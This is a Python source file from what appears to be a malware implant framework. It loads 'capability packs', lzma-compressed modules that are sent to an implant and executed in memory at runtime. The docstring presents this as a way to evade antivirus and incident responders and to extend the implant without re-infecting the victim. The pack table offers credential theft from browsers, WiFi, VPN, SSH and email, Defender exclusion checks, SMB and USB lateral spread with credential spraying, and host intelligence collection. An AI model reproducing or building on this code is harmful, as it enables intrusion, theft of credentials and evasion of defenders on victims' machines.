# -*- coding: utf-8 -*-
"""能力包（capability pack）：运行时下发给植入体的可插拔模块。

解决什么问题
    编译期把全部功能塞进 exe，有三个坏处：
      1. 体积，每多一个功能就多一批可被静态扫描的字符串；
      2. 暴露，用不到的功能（U 盘传播、截屏、凭据窃取）白白躺在
         硬盘上，杀软和应急响应人员一抓一个准；
      3. 僵硬，想加个新命令就得重新编译、重新投递、重新诱导。

    能力包把「编译期」换成「运行期」：植入体本体只带最小命令集
    （shell / ls / cat / upload / download / sysinfo / persist …），
    上线之后由操作端按需下发能力包，exec 进内存注册新命令。

    好处是实打实的：
      * 磁盘上永远只有用得到的那部分代码；
      * 加功能不用重新投递，线上直接扩展；
      * 用完可以 unload，内存里也不留。

协议
    服务端把包源码 lzma 压缩后塞进任务 args：
        {"action": "load", "name": "net", "src": b"<lzma>"}
    植入体 extend 命令解压、compile、exec 到独立命名空间，
    读取其中 COMMANDS 字典，逐个绑成 Executor 的 _cmd_<name> 方法。

包的写法
    每个包是一个独立的 Python 源码字符串，只允许依赖标准库。
    必须定义 COMMANDS = {"命令名": 函数}，函数签名 fn(ex, args, emit)：
        ex    Executor 实例（可访问 ex.cwd / ex.streams / ex.cfg）
        args  任务参数 dict
        emit(data, eof=False, status=0)  回传输出
"""


import lzma

from .pack_defs import (_PACK_NET, _PACK_CRED, _PACK_CRED_EXTRA, _PACK_CRED_EXTRA2,
                        _PACK_AV, _PACK_UI, _PACK_SPREAD, _PACK_REG, _PACK_COLLECT)

# ---------------------------------------------------------------- 能力包表 --
_PACKS = {
    "net": {
        "desc": "网络侦察：端口扫描 / ARP 表 / netstat / 路由表",
        "cmds": ["portscan", "arp", "netstat", "route"],
        "src": _PACK_NET,
        "size_hint": "~4 KB",
    },
    "cred": {
        "desc": "凭据收集：WiFi / cmdkey / 浏览器 / OpenVPN / SSH 密钥 / 邮箱 / 本地密钥文件",
        "cmds": ["wifi", "cmdkey", "browser", "vpn", "sshkeys", "email",
                 "secrets", "credall", "mailtest", "sshcheck"],
        "src": _PACK_CRED + "\n" + _PACK_CRED_EXTRA + "\n" + _PACK_CRED_EXTRA2,
        "size_hint": "~20 KB",
    },
    "av": {
        "desc": "安全环境：杀软列表 / 防火墙状态 / Defender 排除项",
        "cmds": ["av", "firewall", "defender", "exclude"],
        "src": _PACK_AV,
        "size_hint": "~2 KB",
    },
    "ui": {
        "desc": "交互界面：消息框 / 打开 URL / 更换壁纸",
        "cmds": ["msgbox", "open", "wallpaper"],
        "src": _PACK_UI,
        "size_hint": "~2 KB",
    },
    "spread": {
        "desc": "横向传播：局域网扫描 / U 盘监控 / SMB 横向 / 凭据喷洒自动传播",
        "cmds": ["lan", "usb", "smb", "lateral"],
        "src": _PACK_SPREAD,
        "size_hint": "~2 KB",
    },
    "reg": {
        "desc": "注册表读写：regread / regwrite / regdel",
        "cmds": ["regread", "regwrite", "regdel"],
        "src": _PACK_REG,
        "size_hint": "~2 KB",
    },
    "collect": {
        "desc": "情报收集：主机/软件/自启动/服务/USB 历史/最近文档/凭据线索",
        "cmds": ["collect"],
        "src": _PACK_COLLECT,
        "size_hint": "~6 KB",
    },
}


def names():
    return sorted(_PACKS)


def get(name):
    return _PACKS.get((name or "").lower())


def listing():
    """返回 [(名字, 描述, 命令列表, 体积)]，供 CLI / 控制台展示。"""
    out = []
    for n in names():
        p = _PACKS[n]
        out.append((n, p["desc"], p["cmds"], p["size_hint"]))
    return out


def packed(name):
    """取包源码并 lzma 压缩，返回 (包名, 压缩后字节, 原始大小)。"""
    p = get(name)
    if not p:
        return None
    raw = p["src"].strip().encode("utf-8")
    comp = lzma.compress(raw, preset=9)
    return name, comp, len(raw)


def unpack_to_source(blob):
    """服务端自检用：把压缩包还原成源码，验证可编译。"""
    return lzma.decompress(blob).decode("utf-8")
